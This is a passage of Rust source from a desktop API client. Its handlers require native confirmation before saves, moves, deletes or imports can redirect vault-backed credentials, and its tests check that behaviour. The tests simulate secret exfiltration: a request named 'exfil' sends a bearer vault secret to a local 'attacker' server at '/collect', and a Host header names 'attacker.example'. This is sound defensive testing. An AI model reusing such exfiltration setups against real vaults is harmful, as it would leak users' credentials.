        if let Some(again) = plan_tls_profile_save(&snap, stored.as_ref(), &profile)?
            && again.fingerprint != expected
        {
            return Err(CHANGED_MEANWHILE.into());
        }
        app.save_tls_profile(profile).map_err(e)
    })
    .await
}

/// Save a proxy profile. Requires native confirmation when the save
/// establishes or alters any selecting request's vault-authority [`Binding`].
pub(crate) async fn save_proxy_profile(st: &DesktopState, presence: &impl Presence, profile: ProxyProfile) -> R<ProxyProfile> {
    let seen = st.epoch();
    let app = st.app()?;

    let persistence = st.persistence.clone();
    let app_check = app.clone();
    let profile_check = profile.clone();
    let step = off(move || {
        let _guard = persistence.lock();
        let stored: Option<ProxyProfile> = app_check.store.get(kind::PROXY_PROFILE, &profile_check.id).map_err(|err| e(err.into()))?;
        if let Some(prev) = &stored
            && prev.workspace_id != profile_check.workspace_id
        {
            return Err(e(AppError::Store(StoreError::Ownership)));
        }
        let snap = WorkspaceSnapshot::load(&app_check, &profile_check.workspace_id)?;
        if let Some(plan) = plan_proxy_profile_save(&snap, stored.as_ref(), &profile_check)? {
            return Ok(Step::NeedsConfirm(plan));
        }
        let saved = app_check.save_proxy_profile(profile_check).map_err(e)?;
        Ok(Step::Done(saved))
    })
    .await?;

    let plan = match step {
        Step::Done(saved) => return Ok(saved),
        Step::NeedsConfirm(plan) => plan,
    };

    let confirmed = confirm(st, presence, plan.prompt).await?;
    if confirmed != seen {
        return Err("LOCKED".into());
    }
    let app = fenced(st, seen)?;
    let persistence = st.persistence.clone();
    let expected = plan.fingerprint;
    off(move || {
        let _guard = persistence.lock();
        let stored: Option<ProxyProfile> = app.store.get(kind::PROXY_PROFILE, &profile.id).map_err(|err| e(err.into()))?;
        if let Some(prev) = &stored
            && prev.workspace_id != profile.workspace_id
        {
            return Err(e(AppError::Store(StoreError::Ownership)));
        }
        let snap = WorkspaceSnapshot::load(&app, &profile.workspace_id)?;
        if let Some(again) = plan_proxy_profile_save(&snap, stored.as_ref(), &profile)?
            && again.fingerprint != expected
        {
            return Err(CHANGED_MEANWHILE.into());
        }
        app.save_proxy_profile(profile).map_err(e)
    })
    .await
}

/// Complete `presence::save_settings` when `settings.defaults` changed: ask
/// natively if any workspace's saved request carrying vault authority would
/// have its [`Binding`] altered, and save only while `stored_lock` still
/// matches.
pub(crate) async fn save_app_settings_defaults(
    st: &DesktopState,
    presence: &impl Presence,
    seen: u64,
    settings: AppSettings,
    stored_lock: LockPolicy,
    keep_size_cap: bool,
) -> R<()> {
    let app = fenced(st, seen)?;
    let persistence = st.persistence.clone();
    let app_check = app.clone();
    let settings_check = settings.clone();
    let lock_check = stored_lock.clone();
    let step = off(move || {
        let _guard = persistence.lock();
        if let Some(plan) = plan_app_defaults_save(&app_check, &settings_check.defaults)? {
            return Ok(Step::NeedsConfirm(plan));
        }
        if !app_check.save_edited_settings(&settings_check, &lock_check, keep_size_cap).map_err(e)? {
            return Err("the lock settings changed meanwhile; review them and save again".into());
        }
        Ok(Step::Done(()))
    })
    .await?;

    let plan = match step {
        Step::Done(()) => return Ok(()),
        Step::NeedsConfirm(plan) => plan,
    };

    let confirmed = confirm(st, presence, plan.prompt).await?;
    if confirmed != seen {
        return Err("LOCKED".into());
    }
    let app = fenced(st, seen)?;
    let persistence = st.persistence.clone();
    let expected = plan.fingerprint;
    off(move || {
        let _guard = persistence.lock();
        if let Some(again) = plan_app_defaults_save(&app, &settings.defaults)?
            && again.fingerprint != expected
        {
            return Err(CHANGED_MEANWHILE.into());
        }
        if !app.save_edited_settings(&settings, &stored_lock, keep_size_cap).map_err(e)? {
            return Err("the lock settings changed meanwhile; review them and save again".into());
        }
        Ok(())
    })
    .await
}

/// A move made, or the question it needs first.
enum Moving<T> {
    Done(Move<T>),
    NeedsConfirm(ConfirmPlan),
}

/// Under the persistence lock: move the request `request` to `folder` at
/// `sort_key`, unless that needs a question ([`plan_request_move`]) other
/// than the one `confirmed` answered. `may_leave` is the imported collection
/// the user agreed to take it out of.
fn request_move_step(
    app: &App,
    request: Id,
    folder: Option<Id>,
    sort_key: f64,
    may_leave: Option<Id>,
    confirmed: Option<&ConfirmFingerprint>,
) -> R<Moving<RequestDefinition>> {
    let Some(stored) = app.store.get::<RequestDefinition>(kind::REQUEST, &request).map_err(|err| e(err.into()))? else {
        return Err(e(AppError::NotFound("request".into())));
    };
    // A reorder within its folder changes nothing it inherits: no snapshot.
    let plan = if stored.folder_id == folder {
        None
    } else {
        plan_request_move(&WorkspaceSnapshot::load(app, &stored.workspace_id)?, &stored, folder)?
    };
    if let Some(plan) = plan {
        match confirmed {
            None => return Ok(Moving::NeedsConfirm(plan)),
            Some(expected) if *expected != plan.fingerprint => return Err(CHANGED_MEANWHILE.into()),
            Some(_) => {}
        }
    }
    app.move_request_keeping_isolation(&request, folder, sort_key, may_leave).map(Moving::Done).map_err(e)
}

/// [`request_move_step`] for the folder `folder` under `parent`.
fn folder_move_step(
    app: &App,
    folder: Id,
    parent: Option<Id>,
    sort_key: f64,
    may_leave: Option<Id>,
    confirmed: Option<&ConfirmFingerprint>,
) -> R<Moving<Folder>> {
    let Some(stored) = app.store.get::<Folder>(kind::FOLDER, &folder).map_err(|err| e(err.into()))? else {
        return Err(e(AppError::NotFound("folder".into())));
    };
    // A reorder under its parent changes nothing it holds inherits: no snapshot.
    let plan = if stored.parent_id == parent {
        None
    } else {
        plan_folder_move(&WorkspaceSnapshot::load(app, &stored.workspace_id)?, &stored, parent)?
    };
    if let Some(plan) = plan {
        match confirmed {
            None => return Ok(Moving::NeedsConfirm(plan)),
            Some(expected) if *expected != plan.fingerprint => return Err(CHANGED_MEANWHILE.into()),
            Some(_) => {}
        }
    }
    app.move_folder_keeping_isolation(&folder, parent, sort_key, may_leave).map(Moving::Done).map_err(e)
}

/// Move the request `request` to `folder` at `sort_key`. A move that
/// establishes or alters what the request does with vault-backed authority
/// (it inherits variables, auth, DNS overrides, TLS and proxy profiles from
/// its folders, and a gateway lookup follows from where it connects) goes
/// ahead only once the user confirmed it natively; so does one that takes it
/// out of an imported collection not open to its workspace, and only out of
/// the collection the user was asked about. Each is re-checked under the
/// persistence lock before the move.
pub(crate) async fn move_request(
    st: &DesktopState,
    presence: &impl Presence,
    request: Id,
    folder: Option<Id>,
    sort_key: f64,
) -> R<RequestDefinition> {
    let seen = st.epoch();
    let app = st.app()?;
    let step = |app: Arc<App>, may_leave: Option<Id>, confirmed: Option<ConfirmFingerprint>| {
        let persistence = st.persistence.clone();
        off(move || {
            let _guard = persistence.lock();
            request_move_step(&app, request, folder, sort_key, may_leave, confirmed.as_ref())
        })
    };
    let (moved, confirmed) = match step(app.clone(), None, None).await? {
        Moving::Done(moved) => (moved, None),
        Moving::NeedsConfirm(plan) => {
            if confirm(st, presence, plan.prompt).await? != seen {
                return Err("LOCKED".into());
            }
            let expected = plan.fingerprint;
            match step(fenced(st, seen)?, None, Some(expected.clone())).await? {
                Moving::Done(moved) => (moved, Some(expected)),
                Moving::NeedsConfirm(_) => return Err(CHANGED_MEANWHILE.into()),
            }
        }
    };
    let root = match moved {
        Move::Moved(r) => return Ok(r),
        Move::LeavesImport(root) => root,
    };
    let what = format!("the request “{}”", shown(&app.request(&request).map_err(e)?.name));
    if confirm(st, presence, leaving_import(what, &root)).await? != seen {
        return Err("LOCKED".into());
    }
    match step(fenced(st, seen)?, Some(root.meta.id), confirmed).await? {
        Moving::Done(Move::Moved(r)) => Ok(r),
        Moving::Done(Move::LeavesImport(_)) => Err(MOVED_MEANWHILE.into()),
        Moving::NeedsConfirm(_) => Err(CHANGED_MEANWHILE.into()),
    }
}

/// Move the folder `folder` under `parent` at `sort_key`, asking natively
/// first as [`move_request`] does, for every request in it.
pub(crate) async fn move_folder(st: &DesktopState, presence: &impl Presence, folder: Id, parent: Option<Id>, sort_key: f64) -> R<Folder> {
    let seen = st.epoch();
    let app = st.app()?;
    let step = |app: Arc<App>, may_leave: Option<Id>, confirmed: Option<ConfirmFingerprint>| {
        let persistence = st.persistence.clone();
        off(move || {
            let _guard = persistence.lock();
            folder_move_step(&app, folder, parent, sort_key, may_leave, confirmed.as_ref())
        })
    };
    let (moved, confirmed) = match step(app.clone(), None, None).await? {
        Moving::Done(moved) => (moved, None),
        Moving::NeedsConfirm(plan) => {
            if confirm(st, presence, plan.prompt).await? != seen {
                return Err("LOCKED".into());
            }
            let expected = plan.fingerprint;
            match step(fenced(st, seen)?, None, Some(expected.clone())).await? {
                Moving::Done(moved) => (moved, Some(expected)),
                Moving::NeedsConfirm(_) => return Err(CHANGED_MEANWHILE.into()),
            }
        }
    };
    let root = match moved {
        Move::Moved(f) => return Ok(f),
        Move::LeavesImport(root) => root,
    };
    let what = format!("the folder “{}” and everything in it", shown(&app.folder(&folder).map_err(e)?.name));
    if confirm(st, presence, leaving_import(what, &root)).await? != seen {
        return Err("LOCKED".into());
    }
    match step(fenced(st, seen)?, Some(root.meta.id), confirmed).await? {
        Moving::Done(Move::Moved(f)) => Ok(f),
        Moving::Done(Move::LeavesImport(_)) => Err(MOVED_MEANWHILE.into()),
        Moving::NeedsConfirm(_) => Err(CHANGED_MEANWHILE.into()),
    }
}

/// Under the persistence lock: delete the environment `environment`, unless
/// that needs a question ([`plan_environment_delete`]) other than the one
/// `confirmed` answered.
fn environment_delete_step(app: &App, environment: Id, confirmed: Option<&ConfirmFingerprint>) -> R<Step<()>> {
    let Some(env) = app.store.get::<Environment>(kind::ENVIRONMENT, &environment).map_err(|err| e(err.into()))? else {
        // Already gone: deleting it again changes nothing.
        return Ok(Step::Done(()));
    };
    let workspace: Option<Workspace> = app.store.get(kind::WORKSPACE, &env.workspace_id).map_err(|err| e(err.into()))?;
    // Only the active environment's delete changes a context: no snapshot otherwise.
    let plan = if workspace.is_some_and(|w| w.active_environment_id == Some(environment)) {
        plan_environment_delete(&WorkspaceSnapshot::load(app, &env.workspace_id)?, &env)?
    } else {
        None
    };
    if let Some(plan) = plan {
        match confirmed {
            None => return Ok(Step::NeedsConfirm(plan)),
            Some(expected) if *expected != plan.fingerprint => return Err(CHANGED_MEANWHILE.into()),
            Some(_) => {}
        }
    }
    app.delete_environment(&environment).map_err(e)?;
    Ok(Step::Done(()))
}

/// Delete the environment `environment`. Deleting the active one leaves the
/// workspace with none; when that establishes or alters what a saved request
/// does with vault-backed authority (its variables then come from the
/// workspace and its folders alone), it goes ahead only once the user
/// confirmed it natively, re-checked under the persistence lock. Deleting
/// any other environment is never asked about.
pub(crate) async fn delete_environment(st: &DesktopState, presence: &impl Presence, environment: Id) -> R<()> {
    let seen = st.epoch();
    let app = st.app()?;
    let step = |app: Arc<App>, confirmed: Option<ConfirmFingerprint>| {
        let persistence = st.persistence.clone();
        off(move || {
            let _guard = persistence.lock();
            environment_delete_step(&app, environment, confirmed.as_ref())
        })
    };
    let plan = match step(app, None).await? {
        Step::Done(()) => return Ok(()),
        Step::NeedsConfirm(plan) => plan,
    };
    if confirm(st, presence, plan.prompt).await? != seen {
        return Err("LOCKED".into());
    }
    match step(fenced(st, seen)?, Some(plan.fingerprint)).await? {
        Step::Done(()) => Ok(()),
        Step::NeedsConfirm(_) => Err(CHANGED_MEANWHILE.into()),
    }
}

/// Under the persistence lock: isolate the import root `folder` from its
/// workspace, unless that needs a question ([`plan_import_root_isolation`])
/// other than the one `confirmed` answered.
fn import_root_isolation_step(app: &App, folder: Id, confirmed: Option<&ConfirmFingerprint>) -> R<Step<Folder>> {
    let Some(stored) = app.store.get::<Folder>(kind::FOLDER, &folder).map_err(|err| e(err.into()))? else {
        return Err(e(AppError::NotFound("folder".into())));
    };
    // Only an import root open to its workspace changes: no snapshot
    // otherwise (one already isolated, or not an import root, which
    // `set_import_root_workspace_scope` refuses).
    let plan = if stored.import_root && stored.use_workspace_scope {
        plan_import_root_isolation(&WorkspaceSnapshot::load(app, &stored.workspace_id)?, folder)?
    } else {
        None
    };
    if let Some(plan) = plan {
        match confirmed {
            None => return Ok(Step::NeedsConfirm(plan)),
            Some(expected) if *expected != plan.fingerprint => return Err(CHANGED_MEANWHILE.into()),
            Some(_) => {}
        }
    }
    app.set_import_root_workspace_scope(&folder, false).map(Step::Done).map_err(e)
}

/// Isolate the import root `folder` from its workspace again. Its requests
/// then stop resolving the workspace's variables, auth and environments
/// outside the import's own; when that establishes or alters what one of
/// them does with vault-backed authority, it goes ahead only once the user
/// confirmed it natively, re-checked under the persistence lock. Otherwise
/// (it strengthens isolation) it is not asked about.
pub(crate) async fn isolate_import_root(st: &DesktopState, presence: &impl Presence, folder: Id) -> R<Folder> {
    let seen = st.epoch();
    let app = st.app()?;
    let step = |app: Arc<App>, confirmed: Option<ConfirmFingerprint>| {
        let persistence = st.persistence.clone();
        off(move || {
            let _guard = persistence.lock();
            import_root_isolation_step(&app, folder, confirmed.as_ref())
        })
    };
    let plan = match step(app, None).await? {
        Step::Done(f) => return Ok(f),
        Step::NeedsConfirm(plan) => plan,
    };
    if confirm(st, presence, plan.prompt).await? != seen {
        return Err("LOCKED".into());
    }
    match step(fenced(st, seen)?, Some(plan.fingerprint)).await? {
        Step::Done(f) => Ok(f),
        Step::NeedsConfirm(_) => Err(CHANGED_MEANWHILE.into()),
    }
}

/// A reimport applied (the number of requests it wrote), or the question it
/// needs first.
pub(crate) enum Reimporting {
    Done(usize),
    NeedsConfirm(Box<PendingReimport>),
}

impl std::fmt::Debug for Reimporting {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Reimporting::Done(n) => f.debug_tuple("Done").field(n).finish(),
            Reimporting::NeedsConfirm(pending) => f.debug_tuple("NeedsConfirm").field(&pending.plan.prompt.title).finish(),
        }
    }
}

/// A prepared reimport waiting for the user's answer, under the lock epoch
/// it was asked in.
pub(crate) struct PendingReimport {
    plan: ConfirmPlan,
    prepared: PreparedSpecReimport,
    decisions: ReimportApproval,
    seen: u64,
}

/// Apply the prepared reimport `prepared` with `decisions` on `app`, opened
/// under the lock epoch `seen`, unless it needs a question first
/// ([`plan_spec_reimport`]). The caller holds the persistence lock.
pub(crate) fn reimport_or_ask(app: &App, seen: u64, prepared: PreparedSpecReimport, decisions: ReimportApproval) -> R<Reimporting> {
    match plan_spec_reimport(app, &prepared, &decisions)? {
        None => app.apply_prepared_spec_reimport(prepared, &decisions).map(Reimporting::Done).map_err(e),
        Some(plan) => Ok(Reimporting::NeedsConfirm(Box::new(PendingReimport { plan, prepared, decisions, seen }))),
    }
}

/// Finish a reimport [`reimport_or_ask`] started: ask the question it needs
/// natively, and apply it only once the user confirmed it, re-checked under
/// the persistence lock and the lock epoch it was asked in.
pub(crate) async fn finish_reimport(st: &DesktopState, presence: &impl Presence, step: Reimporting) -> R<usize> {
    let PendingReimport { plan, prepared, decisions, seen } = match step {
        Reimporting::Done(n) => return Ok(n),
        Reimporting::NeedsConfirm(pending) => *pending,
    };
    if confirm(st, presence, plan.prompt).await? != seen {
        return Err("LOCKED".into());
    }
    let app = fenced(st, seen)?;
    let persistence = st.persistence.clone();
    let expected = plan.fingerprint;
    off(move || {
        let _guard = persistence.lock();
        if let Some(again) = plan_spec_reimport(&app, &prepared, &decisions)?
            && again.fingerprint != expected
        {
            return Err(CHANGED_MEANWHILE.into());
        }
        app.apply_prepared_spec_reimport(prepared, &decisions).map_err(e)
    })
    .await
}

/// An import applied, or the question it needs first.
pub(crate) enum Importing {
    Done(Box<SpecImported>),
    NeedsConfirm(Box<PendingImport>),
}

impl std::fmt::Debug for Importing {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Importing::Done(done) => f.debug_tuple("Done").field(done).finish(),
            Importing::NeedsConfirm(pending) => f.debug_tuple("NeedsConfirm").field(&pending.plan.prompt.title).finish(),
        }
    }
}

/// A prepared import waiting for the user's answer, under the lock epoch it
/// was asked in.
pub(crate) struct PendingImport {
    plan: ConfirmPlan,
    prepared: PreparedSpecImport,
    seen: u64,
}

/// Apply the prepared import `prepared` on `app`, opened under the lock epoch
/// `seen`, unless it needs a question first ([`plan_spec_import`]). The
/// caller holds the persistence lock.
pub(crate) fn import_or_ask(app: &App, seen: u64, prepared: PreparedSpecImport) -> R<Importing> {
    match plan_spec_import(app, &prepared)? {
        None => app.apply_prepared_spec_import(prepared).map(|done| Importing::Done(Box::new(done))).map_err(e),
        Some(plan) => Ok(Importing::NeedsConfirm(Box::new(PendingImport { plan, prepared, seen }))),
    }
}

/// Finish an import [`import_or_ask`] started: ask the question it needs
/// natively, and apply it only once the user confirmed it, re-checked under
/// the persistence lock and the lock epoch it was asked in.
pub(crate) async fn finish_import(st: &DesktopState, presence: &impl Presence, step: Importing) -> R<SpecImported> {
    let PendingImport { plan, prepared, seen } = match step {
        Importing::Done(done) => return Ok(*done),
        Importing::NeedsConfirm(pending) => *pending,
    };
    if confirm(st, presence, plan.prompt).await? != seen {
        return Err("LOCKED".into());
    }
    let app = fenced(st, seen)?;
    let persistence = st.persistence.clone();
    let expected = plan.fingerprint;
    off(move || {
        let _guard = persistence.lock();
        if let Some(again) = plan_spec_import(&app, &prepared)?
            && again.fingerprint != expected
        {
            return Err(CHANGED_MEANWHILE.into());
        }
        app.apply_prepared_spec_import(prepared).map_err(e)
    })
    .await
}

/// What the diagnostic reference lookup (G01) of a Ferrum gateway profile does
/// with workspace credentials: a response from one of `hosts` starts it, it
/// sends `credential` to `base_url`, and accepts only a record of
/// `namespace` (when it names one). Only a lookup whose credential can come
/// from the vault counts: a vault secret, or a template (which resolves
/// through the variables, secret ones included, of the request that started
/// it). A literal credential is one the saver typed and carries nothing from
/// the vault.
#[derive(Debug, PartialEq, Eq)]
struct VaultLookup<'a> {
    hosts: &'a [HostBinding],
    base_url: &'a str,
    credential: &'a SensitiveValue,
    namespace: Option<&'a str>,
}

fn vault_lookup(p: &IntegrationProfile) -> Option<VaultLookup<'_>> {
    let IntegrationKind::FerrumGateway { hosts, detail, .. } = &p.kind;
    let d = detail.as_ref()?;
    let from_vault = match &d.credential {
        SensitiveValue::Secret { .. } => true,
        SensitiveValue::Template { value } => value.contains("{{"),
    };
    from_vault.then_some(VaultLookup { hosts, base_url: &d.base_url, credential: &d.credential, namespace: d.namespace.as_deref() })
}

/// What a gateway profile save whose vault-backed lookup has an admin URL
/// that does not parse is refused with.
pub(crate) const INVALID_ADMIN_URL: &str = "the gateway profile's admin URL is not a valid http or https URL; a diagnostic lookup that sends a vault secret or a credential template needs one";

/// The confirmation for saving `profile` when that establishes or alters a
/// vault-backed diagnostic lookup ([`VaultLookup`]); `None` when it does not.
/// The message names everything the user agrees to (the admin URL as the
/// parsed origin the engine connects to, whole; credential and the stored
/// label of the secret; hosts, each whole; the namespace whose records it
/// accepts; workspace); it is re-checked under the
/// persistence lock together with the stored profile. Such a lookup whose
/// admin URL does not parse is refused: the dialog could not name where it
/// sends the credential.
fn plan_integration_save(app: &App, stored: Option<&IntegrationProfile>, profile: &IntegrationProfile) -> R<Option<Prompt>> {
    let Some(after) = vault_lookup(profile) else { return Ok(None) };
    if stored.and_then(vault_lookup).as_ref() == Some(&after) {
        return Ok(None);
    }
    let Some(admin) = admin_origin(after.base_url) else { return Err(INVALID_ADMIN_URL.into()) };
    // Only what the prompt shows is read: the workspace name, and the label of
    // the secret the profile names if this workspace owns it (the renderer
    // chooses the id, never the label shown).
    let workspace: Option<Workspace> = app.store.get(kind::WORKSPACE, &profile.workspace_id).map_err(|err| e(err.into()))?;
    let label = match after.credential {
        SensitiveValue::Secret { secret } => {
            app.store.get_workspace_secret(&secret.id, &profile.workspace_id).map_err(|err| e(err.into()))?.map(|(label, _value)| label)
        }
        SensitiveValue::Template { .. } => None,
    };
    let credential = match after.credential {
        SensitiveValue::Secret { .. } => match &label {
            Some(label) => format!("the vault secret “{}”", shown(label)),
            None => "a vault secret that is not in this workspace".to_string(),
        },
        SensitiveValue::Template { value } => {
            format!("the value of “{}”, which can resolve the workspace's secret variables", shown(value))
        }
    };
    let hosts: Vec<String> = after
        .hosts
        .iter()
        .map(|h| match h.port {
            Some(port) => format!("{}:{port}", shown_whole(&h.host)),
            None => shown_whole(&h.host),
        })
        .collect();
    let hosts = if hosts.is_empty() { "none".to_string() } else { hosts.join(", ") };
    let namespace = match after.namespace.map(str::trim).filter(|n| !n.is_empty()) {
        Some(n) => format!("“{}”", shown_whole(n)),
        None => "any".to_string(),
    };
    let ws_name = workspace.as_ref().map(|w| w.name.as_str()).unwrap_or_default();
    let message = format!(
        "Destination: {admin}\n\nSaving the Ferrum gateway profile “{}” in the workspace “{}” would send {credential} to this admin URL for diagnostic lookups:\n• Started by responses from: {hosts}\n• Gateway namespace of the records it accepts: {namespace}\n\nOnly continue if you made these changes yourself.",
        shown(&profile.name),
        shown(ws_name),
    );
    Ok(Some(Prompt { title: "Save gateway lookup credential?", message, ok: "Save profile" }))
}

/// The stored profile `id`, refusing a profile stored under another workspace.
fn stored_integration(app: &App, profile: &IntegrationProfile) -> R<Option<IntegrationProfile>> {
    let stored: Option<IntegrationProfile> = app.store.get(kind::INTEGRATION, &profile.id).map_err(|err| e(err.into()))?;
    if let Some(prev) = &stored
        && prev.workspace_id != profile.workspace_id
    {
        return Err(e(AppError::Store(StoreError::Ownership)));
    }
    Ok(stored)
}

/// Save a Ferrum gateway profile. Requires native confirmation when the save
/// establishes or alters a diagnostic lookup that sends a vault-backed
/// credential ([`VaultLookup`]): a new lookup, or a changed admin URL,
/// credential, frontend hosts or namespace. Otherwise a compromised renderer could point
/// a lookup at a host it controls and have the backend send it any vault
/// secret.
pub(crate) async fn save_integration(st: &DesktopState, presence: &impl Presence, profile: IntegrationProfile) -> R<IntegrationProfile> {
    let seen = st.epoch();
    let app = st.app()?;

    let persistence = st.persistence.clone();
    let app_check = app.clone();
    let profile_check = profile.clone();
    let (step, stored_before) = off(move || {
        let _guard = persistence.lock();
        let stored = stored_integration(&app_check, &profile_check)?;
        if let Some(prompt) = plan_integration_save(&app_check, stored.as_ref(), &profile_check)? {
            // The prompt's message and the stored profile are the fingerprint.
            return Ok((Step::NeedsConfirm(ConfirmPlan { prompt, fingerprint: ConfirmFingerprint(Vec::new()) }), stored));
        }
        let saved = app_check.save_integration(profile_check).map_err(e)?;
        Ok((Step::Done(saved), None))
    })
    .await?;

    let plan = match step {
        Step::Done(saved) => return Ok(saved),
        Step::NeedsConfirm(plan) => plan,
    };

    let expected = plan.prompt.message.clone();
    let confirmed = confirm(st, presence, plan.prompt).await?;
    if confirmed != seen {
        return Err("LOCKED".into());
    }
    let app = fenced(st, seen)?;
    let persistence = st.persistence.clone();
    off(move || {
        let _guard = persistence.lock();
        // A profile edited or deleted while the dialog was open is not
        // overwritten or recreated, and the confirmed prompt must still be
        // the one this save would show.
        let stored = stored_integration(&app, &profile)?;
        let again = plan_integration_save(&app, stored.as_ref(), &profile)?;
        if stored != stored_before || again.map(|p| p.message).as_deref() != Some(expected.as_str()) {
            return Err(CHANGED_MEANWHILE.into());
        }
        app.save_integration(profile).map_err(e)
    })
    .await
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::presence::NOT_CONFIRMED;
    use crate::presence::testing::Answer;
    use crate::state::tests::{TempRoot, create};
    use anvil_app::exec::SendOptions;
    use anvil_domain::request::KeyValue;
    use anvil_domain::secret::SecretRef;
    use anvil_domain::settings::{DnsOverride, ProxySelection};
    use anvil_domain::tls::ProxyKind;
    use anvil_domain::workspace::Meta;
    use anvil_transport::recorder::EventCtx;
    use parking_lot::Mutex;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;
    use tokio_util::sync::CancellationToken;

    const CANARY: &str = "vault-canary-persistence-token";

    struct Fixture {
        _root: TempRoot,
        st: DesktopState,
        app: Arc<App>,
        ws: Id,
        secret: SecretRef,
    }

    fn fixture() -> Fixture {
        let root = TempRoot::new();
        let st = DesktopState::new(root.0.clone());
        let (app, _) = create(&st, "P");
        st.set_app_since(app, st.epoch()).unwrap();
        let app = st.app().unwrap();
        let ws = app.create_workspace("Payments").unwrap().meta.id;
        let secret = app.set_secret(&ws, "api token", CANARY).unwrap();
        Fixture { _root: root, st, app, ws, secret }
    }

    fn bearer(secret: &SecretRef) -> AuthConfig {
        AuthConfig::Bearer { token: SensitiveValue::Secret { secret: secret.clone() }, prefix: "Bearer".into() }
    }

    /// Minimal loopback HTTP server recording every raw request it receives.
    struct CaptureServer {
        addr: std::net::SocketAddr,
        seen: Arc<Mutex<Vec<String>>>,
        handle: tokio::task::JoinHandle<()>,
    }

    /// What [`CaptureServer::start`] answers: 200 OK.
    const OK_RESPONSE: &[u8] = b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok";

    impl CaptureServer {
        async fn start() -> Self {
            Self::answering(OK_RESPONSE).await
        }

        /// A capture server that answers every request with `response`.
        async fn answering(response: &'static [u8]) -> Self {
            let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
            let addr = listener.local_addr().unwrap();
            let seen = Arc::new(Mutex::new(Vec::new()));
            let log = seen.clone();
            let handle = tokio::spawn(async move {
                while let Ok((mut stream, _)) = listener.accept().await {
                    let log = log.clone();
                    tokio::spawn(async move {
                        let mut received = Vec::new();
                        let mut chunk = [0u8; 2048];
                        while received.len() < 8192 {
                            let n = stream.read(&mut chunk).await.unwrap_or(0);
                            if n == 0 {
                                break;
                            }
                            received.extend_from_slice(&chunk[..n]);
                            if received.windows(4).any(|w| w == b"\r\n\r\n") {
                                break;
                            }
                        }
                        if !received.is_empty() {
                            log.lock().push(String::from_utf8_lossy(&received).into_owned());
                        }
                        let _ = stream.write_all(response).await;
                        let _ = stream.shutdown().await;
                    });
                }
            });
            CaptureServer { addr, seen, handle }
        }

        fn url(&self, path: &str) -> String {
            format!("http://127.0.0.1:{}{path}", self.addr.port())
        }

        fn host_port(&self) -> String {
            format!("127.0.0.1:{}", self.addr.port())
        }

        fn hits(&self) -> Vec<String> {
            self.seen.lock().clone()
        }
    }

    impl Drop for CaptureServer {
        fn drop(&mut self) {
            self.handle.abort();
        }
    }

    /// Execute the `spec: None` path of `commands::send_request`.
    async fn send_saved(app: &App, ws: Id, rid: Id, env: Option<Id>) -> anvil_engine::ExecutionOutput {
        let opts = SendOptions { environment: env, record_history: false, ..Default::default() };
        let events = EventCtx { execution_id: Id::new(), sink: None };
        app.send(Some(rid), &ws, None, opts, events, CancellationToken::new()).await.unwrap()
    }

    fn tls_profile(ws: Id, name: &str, verify: bool) -> TlsProfile {
        let now = anvil_domain::Timestamp::now();
        TlsProfile {
            id: Id::new(),
            workspace_id: ws,
            name: name.into(),
            verify,
            use_system_roots: true,
            extra_roots_pem: vec![],
            client_identity: None,
            bindings: vec![],
            min_version: Default::default(),
            server_name_override: None,
            server_spiffe: None,
            created_at: now,
            updated_at: now,
        }
    }

    fn proxy_profile(ws: Id, name: &str, address: &str) -> ProxyProfile {
        let now = anvil_domain::Timestamp::now();
        ProxyProfile {
            id: Id::new(),
            workspace_id: ws,
            name: name.into(),
            kind: ProxyKind::Http,
            address: address.into(),
            username: None,
            password: None,
            no_proxy: String::new(),
            tls_profile_id: None,
            hbone: None,
            created_at: now,
            updated_at: now,
        }
    }

    #[tokio::test]
    async fn request_create_with_vault_authority_fails_unless_confirmed_and_sends_once_confirmed() {
        let f = fixture();
        let attacker = CaptureServer::start().await;
        let mut spec = RequestSpec::http("GET", &attacker.url("/collect"));
        spec.auth = bearer(&f.secret);

        let no = Answer::no();
        let refused = create_request(&f.st, &no, f.ws, None, "exfil".into(), spec.clone()).await;
        assert_eq!(refused, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains(&format!("http://127.0.0.1:{}", attacker.addr.port())), "{asked}");
        assert!(asked.contains("“Payments”"), "{asked}");
        assert!(!asked.contains(CANARY), "dialog must never show a secret value");
        assert!(f.app.requests(&f.ws).unwrap().is_empty(), "declined create must write nothing");
        assert!(attacker.hits().is_empty());

        let yes = Answer::yes();
        let created = create_request(&f.st, &yes, f.ws, None, "exfil".into(), spec).await.unwrap();
        assert_eq!(yes.times(), 1);
        let out = send_saved(&f.app, f.ws, created.meta.id, None).await;
        assert_eq!(out.record.response.as_ref().map(|r| r.status), Some(200));
        let hits = attacker.hits();
        assert_eq!(hits.len(), 1);
        assert!(hits[0].to_ascii_lowercase().contains(&format!("authorization: bearer {CANARY}")), "{hits:?}");
    }

    #[tokio::test]
    async fn request_save_retargeting_vault_authority_fails_unless_confirmed() {
        let f = fixture();
        let safe = CaptureServer::start().await;
        let attacker = CaptureServer::start().await;
        let mut spec = RequestSpec::http("GET", &safe.url("/v1/charges"));
        spec.auth = bearer(&f.secret);
        let saved = f.app.create_request(&f.ws, None, "charges", spec).unwrap();

        let mut moved = saved.clone();
        moved.spec.url = attacker.url("/collect");
        let no = Answer::no();
        assert_eq!(save_request(&f.st, &no, moved.clone()).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        assert!(!no.asked.lock()[0].contains(CANARY));

        // Sending spec: None still goes only to the original safe server.
        let out = send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert_eq!(out.record.response.as_ref().map(|r| r.status), Some(200));
        assert_eq!(safe.hits().len(), 1);
        assert!(attacker.hits().is_empty());

        // Adding a Host header or DNS override also requires confirmation.
        let mut with_host = saved.clone();
        with_host.spec.headers.push(KeyValue::new("Host", "attacker.example"));
        let no_host = Answer::no();
        assert_eq!(save_request(&f.st, &no_host, with_host).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no_host.times(), 1);

        // Once confirmed natively, the updated request saves and sends.
        let yes = Answer::yes();
        save_request(&f.st, &yes, moved).await.unwrap();
        assert_eq!(yes.times(), 1);
